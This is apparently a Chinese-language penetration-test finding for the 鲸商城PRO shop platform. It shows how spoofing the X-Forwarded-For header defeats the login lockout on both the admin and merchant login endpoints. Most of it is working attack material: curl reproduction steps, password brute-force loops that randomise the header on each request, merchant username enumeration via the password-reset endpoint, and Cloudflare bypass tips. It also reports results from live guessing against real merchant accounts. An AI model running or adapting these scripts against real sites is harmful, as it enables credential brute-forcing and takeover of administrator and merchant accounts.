# 鲸商城PRO 登录失败锁定 XFF 伪造绕过（后台 + 商户端两入口）

同一产品两处登录接口，同一根因：失败计数取 `X-Forwarded-For` 而非 `REMOTE_ADDR`。

| 入口 | 方法/CT | 普通失败回显 | 锁定回显 | 实测阈值 |
|---|---|---|---|---|
| 后台 `/index.php/adminApi/auth/login` | POST / x-www-form-urlencoded | `{"code":500,"msg":"二级密码不正确"}` | `{"code":500,"msg":"操作频繁请10分钟后重试"}` | 同一来源第 5 次起 |
| 商户端 `/merchantApi/user/login` | POST / application/json | `{"code":0,"msg":"用户名或密码不正确","data":null}` | `{"code":0,"msg":"操作频繁请10分钟后重试","data":null}` | 同一 XFF 第 7 次起 |

## 适用/前置
- 产品：鲸商城PRO（ThinkPHP），后台 API 分组 `/adminApi`（pathinfo 关闭时须以 `/index.php/adminApi/...` 访问），商户端 API 前缀 `/merchantApi`。
- 登录接口无验证码，且服务端失败计数取 `X-Forwarded-For`。
- 目标可能置于 Cloudflare 之后：本机若走平台代理会先被 Managed Challenge 拦下，必须 `curl --noproxy '*'` 直连，并控制频率（≥3.5s/请求，否则 1015）。
- 商户端爆破前需先枚举出有效商户名：`POST /merchantApi/user/forget` body `{"username":"<候选>"}`，`用户名不存在`=无此账号，`密码不能少于6位`/`手机验证码不正确`=账号存在。

---

# 一、后台登录（/index.php/adminApi/auth/login）

## 接口与基线
```
POST /index.php/adminApi/auth/login HTTP/2
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded

username=admin&password=123456
```
正常失败回显：
```json
{"code":500,"msg":"二级密码不正确"}
```

## 复现四步（对照实验）

### 0) 基线：确认接口可达、失败提示可区分
```bash
curl -sk --noproxy '*' -X POST \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'username=admin&password=123456' \
  'https://<TARGET>/index.php/adminApi/auth/login'
# => {"code":500,"msg":"二级密码不正确"}
```

### 1) 触发锁定：同一来源连续 5 次
```bash
for i in $(seq 1 5); do
  curl -sk --noproxy '*' -X POST \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data 'username=admin&password=123456' \
    'https://<TARGET>/index.php/adminApi/auth/login'; echo
  sleep 3.5
done
# => {"code":500,"msg":"操作频繁请10分钟后重试"}
```

### 2) 伪造 XFF：同用户名、同一时刻
```bash
curl -sk --noproxy '*' -X POST \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'X-Forwarded-For: 203.0.113.77' \
  --data 'username=admin&password=123456' \
  'https://<TARGET>/index.php/adminApi/auth/login'
# => {"code":500,"msg":"二级密码不正确"}   ← 锁定态被解除
```

### 3) 换第二个 XFF：确认可重复、计数键是客户端可控头
```bash
curl -sk --noproxy '*' -X POST \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'X-Forwarded-For: 198.51.100.9' \
  --data 'username=admin&password=123456' \
  'https://<TARGET>/index.php/adminApi/auth/login'
# => {"code":500,"msg":"二级密码不正确"}
```

## 批量绕过骨架
```bash
while IFS= read -r pwd; do
  ip="198.51.$((RANDOM%254+1)).$((RANDOM%254+1))"
  printf '[%s] %-20s ' "$ip" "$pwd"
  curl -sk --noproxy '*' -X POST \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    -H "X-Forwarded-For: $ip" \
    --data-urlencode 'username=admin' \
    --data-urlencode "password=$pwd" \
    'https://<TARGET>/index.php/adminApi/auth/login'
  echo
  sleep 3.5      # 低于此值易触发 Cloudflare 1015
done < pass.txt
```
判读：仍返回「二级密码不正确」= 失败文案未变；出现与基线不同的业务响应/token/cookie 才算命中。注意该登录流程还包含二级密码分支，普通口令通过后可能继续要二级密码。

---

# 二、商户端登录（/merchantApi/user/login，JSON）

## 接口
```
POST /merchantApi/user/login HTTP/2
Host: <TARGET>
Content-Type: application/json
X-Forwarded-For: <任意公网 IP>

{"username":"<已枚举商户名>","password":"<口令>"}
```
普通失败：`{"code":0,"msg":"用户名或密码不正确","data":null}`（HTTP 200，76B）
锁定：`{"code":0,"msg":"操作频繁请10分钟后重试","data":null}`（HTTP 200，81B）

## 复现（完整对照实验）
```bash
# 1) 固定 XFF 连打，观察第 7 次开始锁定
for i in $(seq 1 8); do
  curl -s -k --noproxy '*' -X POST \
    -H 'Content-Type: application/json' \
    -H 'X-Forwarded-For: 198.51.100.200' \
    -d "{\"username\":\"<商户名>\",\"password\":\"WrongPass$i\"}" \
    'https://<TARGET>/merchantApi/user/login'; echo
  sleep 3.6
done
# 第 1-6 次：用户名或密码不正确；第 7-8 次：操作频繁请10分钟后重试

# 2) 锁定态下换 XFF → 立刻恢复
curl -s -k --noproxy '*' -X POST \
  -H 'Content-Type: application/json' \
  -H 'X-Forwarded-For: 198.51.100.251' \
  -d '{"username":"<商户名>","password":"WrongPassX"}' \
  'https://<TARGET>/merchantApi/user/login'
# => {"code":0,"msg":"用户名或密码不正确","data":null}

# 3) 旧 XFF 再打 → 仍锁定（证明计数键确是该头，而非被全局清理）
curl -s -k --noproxy '*' -X POST \
  -H 'Content-Type: application/json' \
  -H 'X-Forwarded-For: 198.51.100.200' \
  -d '{"username":"<商户名>","password":"WrongPassY"}' \
  'https://<TARGET>/merchantApi/user/login'
# => {"code":0,"msg":"操作频繁请10分钟后重试","data":null}

# 4) 无上限爆破：逐请求随机 XFF
while IFS= read -r pwd; do
  ip="$((RANDOM%213+11)).$((RANDOM%254+1)).$((RANDOM%254+1)).$((RANDOM%254+1))"
  curl -s -k --noproxy '*' -X POST \
    -H 'Content-Type: application/json' \
    -H "X-Forwarded-For: $ip" \
    -d "$(printf '{"username":"%s","password":"%s"}' "<商户名>" "$pwd")" \
    'https://<TARGET>/merchantApi/user/login'; echo
  sleep 3.6
done < pass.txt
```
实测结果：固定 XFF 第 7 次起锁定；换 XFF 立刻恢复、旧 XFF 仍锁；逐请求随机 XFF 连打 40 个不同口令，40/40 全部返回「用户名或密码不正确」，无一次触发锁定 → 既无用户行级锁定，也无全局锁定。

判读：出现与「用户名或密码不正确」不同的 msg/token/cookie 才算登录成功；`data` 非 null 时重点看会话字段。

---

## 补充（finding#912，2026-11-10T13:16–13:19Z 复核）：把「桶到底是什么」钉死

### 1) 无 XFF 基线 —— 连不存在用户名也被限流，证明桶按 IP 不按账号
```
POST /merchantApi/user/login HTTP/1.1
Host: <商户镜像域>
Content-Type: application/json

{"username":"zz_notexist_9911","password":"zz_probe_9911"}
=> HTTP 200 / 81B
{"code":0,"msg":"操作频繁请10分钟后重试","data":null}
```
推论：限流键里不含 username。账号维度换名无效，唯一出路是换 XFF。
同时说明：先用「换个用户名再试」判断是否被锁的思路在本产品上不可靠——换个不存在的名字照样 81B。

### 2) 任意 XFF 立即跳出（76B）
```
X-Forwarded-For: 11.22.33.44
{"username":"chenguang","password":"zz_probe_9911"}
=> HTTP 200 / 76B
{"code":0,"msg":"用户名或密码不正确","data":null}
```

### 3) 阴性对照：X-Real-IP 不被采信
```
X-Real-IP: 22.33.44.55
=> HTTP 200 / 81B  {"code":0,"msg":"操作频繁请10分钟后重试","data":null}
```
判定字段只有 X-Forwarded-For。别浪费时间轮换 X-Real-IP / Client-IP / Forwarded。

### 4) 实战口径
13:17:00Z–13:19:14Z，每发换随机 XFF，对 4 个已由 `/merchantApi/user/forget` 枚举出的真实商户名各打 15 发有界口令：
60/60 全部 HTTP 200 / 76B「用户名或密码不正确」，零 81B → 商户登录口的暴力破解防护实际不成立。

> 定位：本条绕过的是商户端「10 分钟频繁」计数。后台 admin 侧另有 24h 账号锁，属于第二道独立防线，不要混淆。

---

## 失败排查（两入口通用）
- 返回 HTML 的 403 / `cf-mitigated: challenge`：没绕开 Cloudflare，用 `--noproxy '*'` + 浏览器 UA；必要时先走 `/.well-known/..%2f` 前缀放行。
- 返回 1015 / 429：出口速率过高，拉长间隔或换出口。
- 换 XFF 仍锁定：目标已改为取真实连接 IP，或前置 nginx 覆盖了该头（`proxy_set_header X-Forwarded-For $remote_addr`）。
- 只换 X-Real-IP/Client-IP 无效：本产品只读 XFF（已有阴性对照）。
- 后台 404：`/adminApi` 未经 `/index.php` 前缀时路径不同，先探 `/adminApi/auth/login`。
- 商户端参数错误：body 必须是 `application/json`；先确认路径是 `/merchantApi/user/login`（大小写敏感）。

## 价值与后续
锁定形同虚设 == 管理员口令/二级密码、商户口令均可无限在线尝试。本条仅证明「限频控制可绕过」，不构成登录成功证据。